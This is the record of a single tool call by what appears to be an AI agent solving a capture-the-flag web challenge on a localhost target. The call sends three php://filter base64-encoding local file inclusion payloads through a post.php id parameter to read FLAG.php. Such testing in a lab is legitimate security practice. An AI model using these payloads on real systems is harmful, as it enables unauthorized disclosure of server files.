# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 测试php://filter伪协议是否能绕过basename/路径前缀读取FLAG.php","directly_call_identifier":"php_filter_base64_lfi_payloads","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32835","concurrent":3,"delay-seconds":0,"https":"auto","max-body-size":4096,"method":"GET","paths":"\u003c|TOOL_PARAM_paths_qNpm|\u003e\n/post.php?id=php://filter/convert.base64-encode/resource=/FLAG.php\n/post.php?id=php://filter/convert.base64-encode/resource=/FLAG\n/post.php?id=php://filter/read=convert.base64-encode/resource=/FLAG.php\n\u003c|TOOL_PARAM_paths_END_qNpm|\u003e","redirect-times":0,"timeout":10}}
```

